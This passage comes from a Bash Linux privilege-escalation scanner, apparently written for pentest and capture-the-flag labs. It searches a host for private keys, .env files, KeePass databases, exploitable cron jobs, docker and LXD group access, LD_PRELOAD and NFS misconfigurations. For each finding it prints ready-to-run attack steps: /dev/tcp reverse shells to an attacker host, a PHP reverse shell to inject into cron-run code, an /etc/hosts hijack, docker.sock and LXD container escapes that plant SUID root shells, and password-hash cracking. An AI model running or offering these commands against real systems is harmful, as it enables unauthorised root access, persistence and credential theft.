        else
            _pk_enc=" (unencrypted - usable directly)"
        fi
        add_finding "P8" "$_pk_kind" "CRITICAL" "$_pk_score" "$_pk_f" "Readable private key${_pk_enc}" \
            "# chmod 600 $_pk_f && ssh -i $_pk_f <user>@<TARGET>\n# If encrypted: ssh2john $_pk_f > h.txt && john h.txt --wordlist=rockyou.txt"
    done < <(safe_find 30 / -type f \( -name '*.pem' -o -name '*.key' -o -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' \) ! -path '/etc/ssl/certs/*' ! -path '/usr/share/ca-certificates/*' ! -path '/usr/lib/ssl/*' 2>/dev/null)

    check_budget || return 0
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "DOTENV" "HIGH" 62 "$f" ".env: DB creds, API keys" "# grep -inE 'pass|secret|key|token' $f"; done < <(safe_find 30 / -name '.env' -type f 2>/dev/null)
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "KEEPASS_DB" "HIGH" 64 "$f" "KeePass DB (crack offline)" "# keepass2john $f > hash.txt && john hash.txt"; done < <(safe_find 30 / -name '*.kdbx' -type f 2>/dev/null)

    check_budget || return 0
    local _bk_f _bk_score _bk_magic
    while IFS= read -r _bk_f; do
        [ -r "$_bk_f" ] && [ -f "$_bk_f" ] || continue
        # Skip OS/package-manager/shared-data noise
        case "$_bk_f" in /var/cache/*|/var/lib/dpkg/*|/usr/share/*|/var/lib/command-not-found/*|/var/lib/mlocate/*|/var/lib/apt/*|*/sources.list.bak) continue ;; esac
        # For .db files: only flag SQLite or files with secret-ish strings
        case "$_bk_f" in *.db)
            _bk_magic="$(head -c 16 "$_bk_f" 2>/dev/null)"
            if [ "${_bk_magic#SQLite format 3}" = "$_bk_magic" ] && ! strings "$_bk_f" 2>/dev/null | head -200 | grep -qiE 'pass|secret|token|api[_-]?key|credential'; then continue; fi
        ;; esac
        _bk_score=50
        case "$_bk_f" in /home/*|/root/*|/opt/*|/srv/*|/var/backups/*|/tmp/*) _bk_score=60 ;; esac
        add_finding "P8" "BACKUP_FILE" "MEDIUM" "$_bk_score" "$_bk_f" "Backup/DB dump" "# strings $_bk_f | grep -iE 'pass|secret|token|key'"
    done < <(safe_find 40 / -type f \( -name '*.bak' -o -name '*.old' -o -name '*.sql' -o -name '*.db' \) ! -path '/var/cache/*' ! -path '/var/lib/dpkg/*' ! -path '/usr/share/*' ! -path '/var/lib/command-not-found/*' 2>/dev/null | head -30)

    check_budget || return 0
    while IFS= read -r f; do add_finding "P8" "GIT_DIR" "MEDIUM" 48 "$f" "Git history may have creds" "# cd $f/.. && git log -p | grep -i password"; done < <(safe_find 25 / -name '.git' -type d 2>/dev/null | head -15)
    while IFS= read -r f; do [ -r "$f" ] && add_finding "P8" "JENKINS_CREDS" "HIGH" 70 "$f" "Jenkins creds" "# cat $f"; done < <(safe_find 20 / \( -name credentials.xml -o -name initialAdminPassword \) -type f 2>/dev/null | grep -iE 'jenkins|secrets')
}

# ==============================================================================
# P8b: SENSITIVE FILE METADATA
# ==============================================================================
enum_sensitive_metadata() {
    check_budget || return 0
    write_section "P8b: SENSITIVE FILE METADATA (existence + stat only)"

    local sensitive_names=(".env" "id_rsa" "id_ed25519" "authorized_keys" ".bash_history" "wp-config.php" "credentials.xml" ".my.cnf" ".pgpass" ".netrc" ".git-credentials" ".kdbx" "tomcat-users.xml")
    local find_expr=()
    for n in "${sensitive_names[@]}"; do
        [ "${#find_expr[@]}" -gt 0 ] && find_expr+=("-o")
        find_expr+=("-name" "$n")
    done

    local root found mode uid score
    for root in /root /home /opt /srv /var/www; do
        check_budget || return 0
        [ -d "$root" ] || continue
        while IFS= read -r found; do
            [ -z "$found" ] && continue; [ -f "$found" ] && [ ! -L "$found" ] || continue
            mode="$(stat -c '%a' "$found" 2>/dev/null)"
            uid="$(stat -c '%u' "$found" 2>/dev/null)"
            score=45
            local world="${mode: -1}"
            case "$world" in 2|3|6|7) score=80 ;; 4|5) score=65 ;; esac
            add_finding "P8" "SENSITIVE_FILE_METADATA" "$score" "$found (mode=$mode uid=$uid)" \
                "Sensitive file exists (metadata only, content not read)." "# ls -l '$found'\n# cat '$found'   (inspect for creds)"
            check_budget || return 0
        done < <(safe_find 25 "$root" -xdev -type f \( "${find_expr[@]}" \) 2>/dev/null)
    done
}

enum_cron_deep_analysis() {
    write_section "P4C: ADVANCED CRON / PROCESS CORRELATION"
    check_budget || { write_growl "Budget exceeded — skipping P4C"; return 0; }

    # Aggregate all readable cron sources (read-only).
    local all_cron="" f
    [ -r /etc/crontab ] && all_cron+="$(cat /etc/crontab 2>/dev/null)"$'\n'
    for f in /etc/cron.d/*; do
        [ -e "$f" ] && [ -r "$f" ] && [ -f "$f" ] && all_cron+="$(cat "$f" 2>/dev/null)"$'\n'
    done
    all_cron+="$(crontab -l 2>/dev/null)"$'\n'
    for f in /var/spool/cron/* /var/spool/cron/crontabs/*; do
        [ -e "$f" ] && [ -r "$f" ] && [ -f "$f" ] && all_cron+="$(cat "$f" 2>/dev/null)"$'\n'
    done

    [ -z "$(printf '%s' "$all_cron" | tr -d '[:space:]')" ] && {
        track_gap "P4C: no readable cron sources"
        return 0
    }

    local line
    while IFS= read -r line; do
        check_budget || { write_growl "Budget exceeded mid-P4C — remaining cron lines skipped"; return 0; }

        # Strip inline comments and skip blanks / env assignments.
        line="${line%%#*}"
        [ -z "$(echo "$line" | xargs 2>/dev/null)" ] && continue
        echo "$line" | grep -Eq '^[[:space:]]*[A-Z_]+=' && continue

        # ---- 1A: Glob patterns operating in a writable directory ----
        if echo "$line" | grep -Eq '\*\.[a-zA-Z0-9]+'; then
            local glob_dir=""
            if echo "$line" | grep -qE 'cd[[:space:]]+(/[^ ;]+)'; then
                glob_dir="$(echo "$line" | grep -oE 'cd[[:space:]]+(/[^ ;]+)' | head -1 | awk '{print $2}')"
            elif echo "$line" | grep -qE '(/[^ ]*)/\*\.'; then
                glob_dir="$(echo "$line" | grep -oE '(/[^ ]*)/\*\.' | head -1 | sed 's|/\*\.||')"
            fi
            if [ -n "$glob_dir" ] && [ -d "$glob_dir" ] && [ -w "$glob_dir" ]; then
                local ext
                ext="$(echo "$line" | grep -oE '\*\.[a-zA-Z0-9]+' | head -1)"
                add_finding "P4C" "CRON_GLOB_WRITABLE_DIR" "CRITICAL" 93 \
                    "Root cron globs $ext in writable dir: $glob_dir" \
                    "Detection: cron uses $ext glob + $glob_dir is writable -> plant a malicious file matching the glob" \
                    "# Plant a malicious $ext file in $glob_dir (e.g. gnuplot system() payload):\n# echo 'system(\"cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\")' > $glob_dir/evil${ext#\\*}\n# Wait for the cron to run, then: /tmp/rootbash -p"
            fi
        fi

        # ---- 1B: Interpreter project directory source-file writability ----
        if echo "$line" | grep -qE '(php[[:space:]]+artisan|python[23]?[[:space:]]+manage\.py|node[[:space:]]+app\.js|node[[:space:]]+server\.js|npm[[:space:]]+start|yarn[[:space:]]+start|flask[[:space:]]+run|rails[[:space:]]+)'; then
            local proj_dir=""
            if echo "$line" | grep -qE 'cd[[:space:]]+(/[^ ;]+)'; then
                proj_dir="$(echo "$line" | grep -oE 'cd[[:space:]]+(/[^ ;]+)' | head -1 | awk '{print $2}')"
            fi
            if [ -n "$proj_dir" ] && [ -d "$proj_dir" ]; then
                local writable_proj_files
                writable_proj_files="$(safe_find 15 "$proj_dir" -maxdepth 4 -type f \
                    \( -name '*.php' -o -name '*.py' -o -name '*.js' -o -name '*.rb' \) \
                    -writable 2>/dev/null | head -5)"
                if [ -n "$writable_proj_files" ]; then
                    local flat_files
                    flat_files="$(printf '%s' "$writable_proj_files" | tr '\n' '|' | sed 's/|/\\n#   /g')"
                    add_finding "P4C" "CRON_PROJECT_WRITABLE" "CRITICAL" 92 \
                        "Root cron project has writable source files: $proj_dir" \
                        "Detection: cron runs an interpreter in $proj_dir + writable source files found (injection point is a framework file, not the entrypoint)" \
                        "# Writable project files:\n#   $flat_files\n# Inject a reverse shell into one of these and wait for the cron run:\n# <?php system('bash -c \"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"'); ?>"
                else
                    track_gap "P4C: cron interpreter project $proj_dir has no writable source files"
                fi
            fi
        fi

        # ---- 1C: curl/wget piped to shell + writable /etc/hosts (DNS hijack) ----
        if echo "$line" | grep -qE '(curl|wget)[[:space:]]+[^|]*\|[[:space:]]*(ba)?sh'; then
            local url hostname
            url="$(echo "$line" | grep -oE '(https?://)?[a-zA-Z0-9._-]+\.[a-zA-Z0-9._-]+(/[^ |]*)?' | head -1)"
            hostname="$(echo "$url" | sed -E 's|https?://||' | cut -d/ -f1)"
            if [ -n "$hostname" ] && [ -w /etc/hosts ]; then
                add_finding "P4C" "CRON_CURL_HOSTS_HIJACK" "CRITICAL" 95 \
                    "Root cron pipes $hostname to shell + /etc/hosts writable" \
                    "Detection: cron pipes curl/wget output to bash + /etc/hosts is writable -> hijack $hostname to attacker IP" \
                    "# echo '<LHOST> $hostname' >> /etc/hosts\n# On <LHOST> serve a malicious script at the matching URL path:\n# mkdir -p downloads/src && echo 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1' > <path-from-cron>\n# sudo python3 -m http.server 80"
            elif [ -n "$hostname" ]; then
                track_gap "P4C: cron curl|bash of $hostname found but /etc/hosts not writable"
            fi
        fi

        # ---- 1D: Root-run command binary dir + parent dirs writability ----
        local abspath
        for abspath in $(echo "$line" | grep -oE '/[A-Za-z0-9._/-]+' 2>/dev/null); do
            # Only consider real existing files (scripts/binaries), skip the glob targets handled above.
            [ -f "$abspath" ] || continue
            local d="$abspath"
            local depth=0
            # Walk the file's directory and parent directories (bounded).
            d="$(dirname "$abspath")"
            while [ -n "$d" ] && [ "$d" != "/" ] && [ "$depth" -lt 6 ]; do
                if [ -d "$d" ] && [ -w "$d" ] && [ ! -L "$d" ]; then
                    add_finding "P4C" "CRON_WRITABLE_PATH_DIR" "HIGH" 84 \
                        "Writable dir in path of root cron binary: $d (binary: $abspath)" \
                        "Detection: root cron references $abspath and $d (its dir or a parent) is writable -> replace/shadow the target" \
                        "# Writable: $d\n# If this is the binary's own dir, replace $abspath with a malicious copy\n# If a parent dir, consider directory-swap / symlink races"
                    break
                fi
                d="$(dirname "$d")"
                depth=$(( depth + 1 ))
            done
        done

    done <<< "$all_cron"
}

# ==============================================================================
# P8C: CREDENTIAL VAULT DISCOVERY
# ==============================================================================
# Discovery only — metadata (paths, table NAMES) is read, never secret content.
# Covers: passpie (.passpie/.keys), pass (.password-store), KeePass .kdbx + .dmp
# (CVE-2023-32784), SQLite credential tables, encrypted archives, mail spools.
# ==============================================================================
enum_credential_vaults() {
    write_section "P8C: CREDENTIAL VAULT DISCOVERY"
    check_budget || { write_growl "Budget exceeded — skipping P8C"; return 0; }

    local passpie_dir pass_dir kdbx sqldb arc mail

    # ---- Passpie — Python password manager (Precious HTB, etc.) ----
    while IFS= read -r passpie_dir; do
        [ -n "$passpie_dir" ] || continue
        [ -d "$passpie_dir" ] || continue
        if [ -r "$passpie_dir/.keys" ]; then
            add_finding "P8C" "PASSPIE_VAULT" "HIGH" 75 \
                "Passpie vault with readable GPG keys: $passpie_dir" \
                "Detection: found .passpie dir + readable .keys (GPG private key material)" \
                "# passpie export --passphrase <cracked> passwords.txt\n# Or crack the key: gpg2john $passpie_dir/.keys > hash.txt && john hash.txt --wordlist=rockyou.txt"
        else
            add_finding "P8C" "PASSPIE_VAULT" "MEDIUM" 60 \
                "Passpie vault directory: $passpie_dir" \
                "Detection: found .passpie dir (.keys not readable)" \
                "# ls -la $passpie_dir\n# passpie list   (if running as the owning user)"
        fi
    done < <(safe_find 20 /home /root -name '.passpie' -type d 2>/dev/null)

    check_budget || { write_growl "Budget exceeded mid-P8C"; return 0; }

    # ---- pass — standard Unix password store ----
    while IFS= read -r pass_dir; do
        [ -n "$pass_dir" ] || continue
        [ -d "$pass_dir" ] || continue
        add_finding "P8C" "PASS_STORE" "MEDIUM" 65 \
            "pass password store: $pass_dir" \
            "Detection: found .password-store directory" \
            "# ls -R $pass_dir   (entry names are the .gpg filenames)\n# If the GPG key is recoverable: pass show <entry>"
    done < <(safe_find 20 /home /root -name '.password-store' -type d 2>/dev/null)

    check_budget || { write_growl "Budget exceeded mid-P8C"; return 0; }

    # ---- KeePass .kdbx (+ nearby memory dump -> CVE-2023-32784, Keeper HTB) ----
    while IFS= read -r kdbx; do
        [ -n "$kdbx" ] || continue
        [ -r "$kdbx" ] || continue
        local kdir has_dump=0
        kdir="$(dirname "$kdbx")"
        if safe_find 10 "$kdir" -maxdepth 2 \
            \( -iname '*.dmp' -o -iname 'KeePass*.dmp' -o -iname 'DumpStack*' \) 2>/dev/null | grep -q .; then
            has_dump=1
        fi
        if [ "$has_dump" -eq 1 ]; then
            add_finding "P8C" "KEEPASS_WITH_DUMP" "HIGH" 82 \
                "KeePass DB + memory dump found near: $kdbx" \
                "Detection: .kdbx + a .dmp in the same directory tree -> CVE-2023-32784 master-password recovery" \
                "# CVE-2023-32784: recover most of the master password from the dump:\n# dotnet run --project keepass-dump-masterkey/src -- $kdir/*.dmp\n# Then open the DB: keepass2john $kdbx > h.txt && john h.txt  (or kpcli --kdb $kdbx)"
        else
            add_finding "P8C" "KEEPASS_DB" "MEDIUM" 65 \
                "KeePass database: $kdbx" \
                "Detection: found a .kdbx database file" \
                "# keepass2john $kdbx > hash.txt && john hash.txt --wordlist=rockyou.txt"
        fi
    done < <(safe_find 30 / -name '*.kdbx' -type f 2>/dev/null | head -10)

    check_budget || { write_growl "Budget exceeded mid-P8C"; return 0; }

    # ---- SQLite application DBs with credential-looking tables (names only) ----
    if command -v sqlite3 >/dev/null 2>&1; then
        while IFS= read -r sqldb; do
            [ -n "$sqldb" ] || continue
            [ -r "$sqldb" ] || continue
            local tables
            tables="$(_hpe_timeout 5 sqlite3 "$sqldb" ".tables" 2>/dev/null)"
            if printf '%s' "$tables" | grep -qiE 'user|admin|account|credential|auth|login|member|passwd'; then
                add_finding "P8C" "SQLITE_CRED_TABLE" "MEDIUM" 68 \
                    "SQLite DB with credential-looking table: $sqldb" \
                    "Detection: sqlite3 .tables lists a user/auth table | tables: $(printf '%s' "$tables" | tr '\n' ' ')" \
                    "# sqlite3 $sqldb '.schema'   (inspect columns)\n# sqlite3 $sqldb 'SELECT * FROM users;'   (or the matching table name)"
            fi
        done < <(safe_find 25 /var/www /opt /srv /home \
            \( -name '*.sqlite' -o -name '*.sqlite3' -o -name '*.db' \) -type f 2>/dev/null | head -20)
    else
        track_gap "P8C: sqlite3 not found — skipping SQLite credential-table scan"
    fi

    check_budget || { write_growl "Budget exceeded mid-P8C"; return 0; }

    # ---- Encrypted / interesting archives that may hold credentials ----
    while IFS= read -r arc; do
        [ -n "$arc" ] || continue
        [ -r "$arc" ] || continue
        add_finding "P8C" "ENCRYPTED_ARCHIVE" "LOW" 50 \
            "Archive worth inspecting: $arc" \
            "Detection: zip/7z/rar archive in home/opt/tmp — may be credential-bearing or password protected" \
            "# Try password reuse from any creds you already found:\n# unzip -P <found_password> $arc   (or 7z x / unrar x)\n# Crack if encrypted: zip2john $arc > h.txt && john h.txt --wordlist=rockyou.txt"
    done < <(safe_find 20 /home /root /opt /tmp -maxdepth 3 \
        \( -name '*.zip' -o -name '*.7z' -o -name '*.rar' \) -type f 2>/dev/null | head -10)

    check_budget || { write_growl "Budget exceeded mid-P8C"; return 0; }

    # ---- Mail spools — password hints / reset emails / tokens ----
    for mail in /var/mail/* /var/spool/mail/*; do
        [ -e "$mail" ] || continue
        [ -f "$mail" ] || continue
        [ -r "$mail" ] || continue
        if grep -qiE 'password|credential|reset|token|secret' "$mail" 2>/dev/null; then
            add_finding "P8C" "MAIL_WITH_CREDS" "MEDIUM" 65 \
                "Mail with credential keywords: $mail" \
                "Detection: grep matched password/credential/reset/token/secret in mail spool" \
                "# less $mail\n# grep -niE 'password|token|reset|secret' $mail"
        fi
    done
}


# ==============================================================================
# P9: DOCKER / LXD / CONTAINER ESCAPE
# ==============================================================================
enum_containers() {
    write_section "P9: DOCKER / LXD / CONTAINER ESCAPE"
    check_budget || return 0

    id 2>/dev/null | grep -q '(docker)' && add_finding "P9" "DOCKER_GROUP" "CRITICAL" 97 "User in docker group" "Root-equivalent: mount host /" "# docker run -v /:/host --rm -it alpine chroot /host sh"
    [ -S /var/run/docker.sock ] && [ -w /var/run/docker.sock ] && add_finding "P9" "DOCKER_SOCKET_WRITABLE" "CRITICAL" 97 "/var/run/docker.sock writable" "Create privileged container via API" "# Writable docker.sock -> host root via API.\n#   Recon:  curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json\n#   Pull:   curl -s -X POST --unix-socket /var/run/docker.sock 'http://localhost/images/create?fromImage=alpine&tag=latest'\n# VARIANT B (persistent SUID bash on host):\n#   curl -s -X POST --unix-socket /var/run/docker.sock -H 'Content-Type: application/json' -d '{\"Image\":\"alpine\",\"Cmd\":[\"/bin/sh\",\"-c\",\"cp /bin/bash /host/tmp/rootbash; chmod +s /host/tmp/rootbash\"],\"HostConfig\":{\"Binds\":[\"/:/host\"]}}' http://localhost/containers/create?name=pe\n#   curl -s -X POST --unix-socket /var/run/docker.sock http://localhost/containers/pe/start\n#   then on host:  /tmp/rootbash -p\n# VARIANT A (reverse shell): swap Cmd to [\"/bin/sh\",\"-c\",\"bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1\"]  (nc -lvnp <LPORT>)\n# CLI equivalent if docker present:  docker run -v /:/host --rm -it alpine chroot /host sh"
    id 2>/dev/null | grep -qE '\(lxd\)|\(lxc\)' && add_finding "P9" "LXD_GROUP" "CRITICAL" 96 "User in lxd/lxc group" "Root via privileged container" "# === lxd/lxc group -> host root ===\n# 1) Need an image. If none present, import a tiny Alpine image:\n#      lxc image import ./alpine.tar.gz --alias alpine   # build on Kali (distrobuilder), or: lxc image copy images:alpine/3.18 local: --alias alpine\n# 2) lxc init alpine privesc -c security.privileged=true\n# 3) lxc config device add privesc hostroot disk source=/ path=/mnt/root recursive=true\n# 4) lxc start privesc\n# 5) lxc exec privesc /bin/sh\n# 6) inside container:  cd /mnt/root   -> full host filesystem, writable as root\n# VARIANT B (persistent): cp /mnt/root/bin/bash /mnt/root/tmp/rootbash; chmod +s /mnt/root/tmp/rootbash   (on host: /tmp/rootbash -p)\n# VARIANT A (reverse shell): lxc exec privesc -- /bin/sh -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'   (nc -lvnp <LPORT>)\n# (first use may need 'lxd init'; add '--project default' if lxc errors)"

    local in_container=0
    [ -f /.dockerenv ] && in_container=1
    grep -qE 'docker|lxc|kubepods' /proc/1/cgroup 2>/dev/null && in_container=1
    if [ "$in_container" = 1 ]; then
        local capeff; capeff="$(grep -i '^CapEff:' /proc/1/status 2>/dev/null | awk '{print $2}')"
        [ "$capeff" = "0000003fffffffff" ] || [ "$capeff" = "000001ffffffffff" ] && \
            add_finding "P9" "PRIVILEGED_CONTAINER" "CRITICAL" 93 "Privileged container (CapEff=$capeff)" "Mount host disk and chroot" "# fdisk -l && mount /dev/sda1 /tmp/host && chroot /tmp/host sh"
        [ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && \
            add_finding "P9" "K8S_SA_TOKEN" "HIGH" 72 "K8s service account token readable" "Use against API server" "# TOKEN=\$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"
    fi
}

# ==============================================================================
# P9b: CONTAINER STORAGE PATHS
# ==============================================================================
enum_snap_lxd_paths() {
    check_budget || return 0
    local p
    for p in /var/lib/lxc /var/snap/lxd; do
        [ -d "$p" ] && [ -r "$p" ] && add_finding "P9" "CONTAINER_STORAGE_PATH" 40 "$p exists and is readable" \
            "LXC/LXD tooling present" "# id | grep -E 'lxd|lxc'"
    done
}

# ==============================================================================
# P10: SHARED LIBRARY HIJACK
# ==============================================================================
enum_shared_libraries() {
    write_section "P10: SHARED LIBRARY HIJACK"
    check_budget || return 0

    local sudo_out; sudo_out="$(sudo -n -l 2>/dev/null)"
    echo "$sudo_out" | grep -qi 'ld_preload' && \
        add_finding "P10" "SUDO_ENV_KEEP_LD_PRELOAD" "CRITICAL" 97 "sudo env_keep retains LD_PRELOAD" \
            "Malicious .so runs as root" "# gcc -fPIC -shared -nostartfiles -o /tmp/preload.so evil.c\n# sudo LD_PRELOAD=/tmp/preload.so <binary>"

    echo "$sudo_out" | grep -qi 'ld_library_path' && \
        add_finding "P10" "SUDO_ENV_KEEP_LD_LIBRARY_PATH" "CRITICAL" 95 "sudo env_keep retains LD_LIBRARY_PATH" \
            "Hijack lib the allowed binary loads" "# ldd <binary>; sudo LD_LIBRARY_PATH=/tmp <binary>"

    [ -e /etc/ld.so.preload ] && [ -w /etc/ld.so.preload ] && \
        add_finding "P10" "LD_SO_PRELOAD_WRITABLE" "CRITICAL" 96 "/etc/ld.so.preload is WRITABLE" \
            "Any .so added loads into ALL binaries incl SUID" "# Compile .so, add path to /etc/ld.so.preload"

    check_budget || return 0
    if command -v ldd >/dev/null 2>&1; then
        local bin missing
        while IFS= read -r bin; do
            [ -z "$bin" ] && continue
            missing="$(ldd "$bin" 2>/dev/null | grep 'not found')"
            [ -n "$missing" ] && add_finding "P10" "SUID_MISSING_LIB" "HIGH" 72 "SUID $bin has missing libs" \
                "Check writable search path" "# ldd $bin; readelf -d $bin | grep -E 'RPATH|RUNPATH'"
        done < <(find / -perm -4000 -type f 2>/dev/null)
    fi
}

enum_nfs_mounts() {
    write_section "P11: NFS + MOUNT EXPLOITS"
    check_budget || return 0

    if [ -r /etc/exports ]; then
        local eline
        while IFS= read -r eline; do
            echo "$eline" | grep -qi 'no_root_squash' && \
                add_finding "P11" "NFS_NO_ROOT_SQUASH" "CRITICAL" 95 "NFS no_root_squash: $(echo "$eline" | awk '{print $1}')" \
                    "Drop SUID binary via NFS" "# === NFS no_root_squash -> root (the cp step was missing) ===\n# On attacker AS ROOT:\n#   mkdir -p /tmp/nfs && mount -t nfs <TARGET>:<share> /tmp/nfs\n# VARIANT B (persistent SUID bash):\n#   cp /bin/bash /tmp/nfs/rootbash && chmod 4755 /tmp/nfs/rootbash\n#   on target:  /tmp/nfs/rootbash -p\n# VARIANT A (connect-back): stage a root-owned setuid wrapper that execs  bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1  (nc -lvnp <LPORT>)"
        done < /etc/exports
    fi

    check_budget || return 0
    local mline mp mopts
    while IFS= read -r mline; do
        mp="$(echo "$mline" | awk '{print $2}')"; mopts="$(echo "$mline" | awk '{print $4}')"
        [ -w "$mp" ] && ! echo ",$mopts," | grep -q ',nosuid,' && \
            add_finding "P11" "WRITABLE_MOUNT_SUID" "HIGH" 78 "Writable mount w/o nosuid: $mp" "SUID can be staged here" "# Place SUID-root binary on this mount"
    done < /proc/mounts 2>/dev/null

    [ -r /etc/fstab ] && grep -iE 'username=|password=|credentials=' /etc/fstab 2>/dev/null | while IFS= read -r fline; do
        add_finding "P11" "FSTAB_CREDENTIALS" "HIGH" 80 "fstab credentials: $fline" "Mount options contain credentials" "# DETECTION: grep -i 'credentials\|password\|username' /etc/fstab\n#\n# METHOD A -- Read the credentials file:\n#   [TARGET] cat $(echo '$fline' | grep -oP 'credentials=\\K[^ ,]+')\n#   [TARGET] Look for username= and password= lines\n#\n# METHOD B -- Try creds for SSH/su:\n#   [TARGET] su <username>   (use the found password)\n#   [KALI] ssh <username>@<TARGET>   (use the found password)\n#   [KALI] nxc ssh <TARGET> -u <username> -p <password>\n#\n# NEXT STEPS: sudo -l with found credentials"
    done
}

# ==============================================================================
# P12: PROCESS MONITOR (pspy-like)
# ==============================================================================
enum_process_monitor() {
    local duration="${1:-0}"
    [ "$duration" -eq 0 ] 2>/dev/null && return 0

    write_section "P12: PROCESS MONITOR — Watching ${duration}s for new processes"
    local end_time=$(( $(date +%s) + duration ))
    local baseline_file="/tmp/.hp_proc_baseline_$$"
    local seen_file="/tmp/.hp_proc_seen_$$"
    > "$baseline_file"; > "$seen_file"

    local pid_dir pid cmdline uid
    for pid_dir in /proc/[0-9]*; do
        pid="${pid_dir##*/}"
        [ -r "/proc/$pid/cmdline" ] || continue
        cmdline="$(tr '\0' ' ' < "/proc/$pid/cmdline" 2>/dev/null)"; [ -n "$cmdline" ] || continue
        uid="$(awk '/^Uid:/{print $2}' "/proc/$pid/status" 2>/dev/null)"
        echo "${pid}|${uid}|${cmdline}" >> "$baseline_file"
    done

    write_track "Baseline: $(wc -l < "$baseline_file") processes. Monitoring..."
    local new_count=0
    while [ "$(date +%s)" -lt "$end_time" ]; do
        for pid_dir in /proc/[0-9]*; do
            pid="${pid_dir##*/}"
            grep -q "^${pid}|" "$baseline_file" 2>/dev/null && continue
            grep -q "^${pid}|" "$seen_file" 2>/dev/null && continue
            [ -r "/proc/$pid/cmdline" ] || continue
            cmdline="$(tr '\0' ' ' < "/proc/$pid/cmdline" 2>/dev/null)"; [ -z "$cmdline" ] && continue

            uid="$(awk '/^Uid:/{print $2}' "/proc/$pid/status" 2>/dev/null)"
            local username; username="$(awk -F: -v u="$uid" '$3==u{print $1}' /etc/passwd 2>/dev/null)"
            [ -z "$username" ] && username="uid:$uid"
            echo "${pid}|${uid}|${cmdline}" >> "$seen_file"
            new_count=$((new_count + 1))

            local tag="[NEW]" rank="LOW" score=30
            local binary; binary="$(echo "$cmdline" | awk '{print $1}')"
            if [ "$uid" = "0" ]; then
                tag="[ROOT]"; rank="HIGH"; score=80
                [ -n "$binary" ] && [ -w "$binary" ] && tag="[CRITICAL:WRITABLE+ROOT]" && rank="CRITICAL" && score=96
            fi
            local color=""; case "$rank" in CRITICAL) color="\033[91m" ;; HIGH) color="\033[93m" ;; *) color="\033[92m" ;; esac
            printf "  ${color}${tag}\033[0m PID=%-6s USER=%-10s CMD=%s\n" "$pid" "$username" "$cmdline"
            [ "$score" -ge 70 ] && add_finding "P12" "PROCESS_WATCH_HIT" "$rank" "$score" "PID=$pid USER=$username CMD=$cmdline" "Process spawned during watch" "# DETECTION: Monitored /proc for new processes over ${WATCH_SECONDS}s\n# [TARGET] ls -la $binary\n# [TARGET] file $binary\n# [TARGET] strings $binary | grep -iE 'pass|exec|system'\n#\n# METHOD A -- If script is writable:\n#   [TARGET] echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> $binary\n#   Wait for next execution, then: /tmp/rootbash -p\n#\n# METHOD B -- If binary calls relative command (PATH hijack):\n#   [TARGET] strings $binary | grep -v '/'\n#   [TARGET] export PATH=/tmp:\$PATH && echo '#!/bin/bash' > /tmp/<cmd> && chmod +x /tmp/<cmd>\n#\n# NEXT STEPS: determine if this runs as root (cron, systemd timer)"
        done
        sleep 1
    done
    write_track "Process monitor complete: ${new_count} new processes detected"
    rm -f "$baseline_file" "$seen_file" 2>/dev/null
}

# ==============================================================================
# REPORTING HELPERS
# ==============================================================================
hp_field() { printf '%s' "$1" | cut -d'|' -f"$2"; }

count_by_rank() {
    local rank="$1" count=0 finding f_rank
    for finding in "${FINDINGS[@]}"; do
        [ -z "$finding" ] && continue
        f_rank=$(printf '%s' "$finding" | cut -d'|' -f4)
        [ "$f_rank" = "$rank" ] && count=$((count+1))
    done
    echo "$count"
}

refresh_counts() {
    CRIT_COUNT=$(count_by_rank "CRITICAL"); HIGH_COUNT=$(count_by_rank "HIGH")
    MED_COUNT=$(count_by_rank "MEDIUM"); LOW_COUNT=$(count_by_rank "LOW")
    INVESTIGATE_COUNT=$(count_by_rank "INVESTIGATE")
}

get_sorted_findings() {
    local i=0 finding score sort_input=""
    for finding in "${FINDINGS[@]}"; do
        [ -z "$finding" ] && { i=$((i+1)); continue; }
        score=$(printf '%s' "$finding" | cut -d'|' -f5); [ -z "$score" ] && score=0
        sort_input+="${score}|${i}"$'\n'
        i=$((i+1))
    done
    printf '%s' "$sort_input" | sort -t'|' -k1,1rn -k2,2n
}

# ==============================================================================
# 1. SAFE MODULE RUNNER — catches crashes, tracks gaps, never kills the tool
#    Supports passing extra arguments to the module function (e.g. -watch secs).
# ==============================================================================
run_module_safe() {
    local module="$1" fn="$2"
    shift 2   # remaining positional params are forwarded to the module fn

    # Check function exists
    if ! declare -F "$fn" >/dev/null 2>&1; then
        write_growl "${module}: ${fn}() not available — skipped"
        track_gap "${module}: ${fn}() not available"
        return 1
    fi

    # Check time budget before doing any work
    if ! check_budget; then
        write_growl "${module}: budget exceeded — skipped"
        track_gap "${module}: budget exceeded before ${fn}"
        return 1
    fi

    # Run with error trapping. rc 0 = clean, rc 1 = normal "nothing found"
    # convention used throughout the tool; anything else is a real crash.
    local rc=0
    "$fn" "$@" 2>/dev/null || rc=$?
    if [ "$rc" -ne 0 ] && [ "$rc" -ne 1 ]; then
        write_growl "${module}: ${fn}() exited with error code $rc (continuing)"
        track_gap "${module}: ${fn}() exited with error code $rc"
    fi
    return 0
}

# ==============================================================================
# 2. COMMAND AVAILABILITY CHECK — report missing required/optional tools
# ==============================================================================
check_tool_availability() {
    write_section "TOOL AVAILABILITY CHECK"

    # Required tools: the tool still runs without them but checks go incomplete.
    local required_tools="stat find grep awk sed id ps"
    # Optional tools: related checks are simply skipped when absent.
    local optional_tools="getcap ss netstat systemctl docker ldd readelf timeout screen tmux sqlite3 python3 perl ruby"

    local tool missing_required=0
    for tool in $required_tools; do
        if ! command -v "$tool" >/dev/null 2>&1; then
            track_gap "Required tool missing: $tool — some checks will be incomplete"
            write_growl "Missing required tool: $tool"
            missing_required=$((missing_required + 1))
        fi
    done
    [ "$missing_required" -eq 0 ] && write_track "All required tools present"

    for tool in $optional_tools; do
        command -v "$tool" >/dev/null 2>&1 || \
            write_track "Optional tool not found: $tool (related checks will be skipped)"
    done

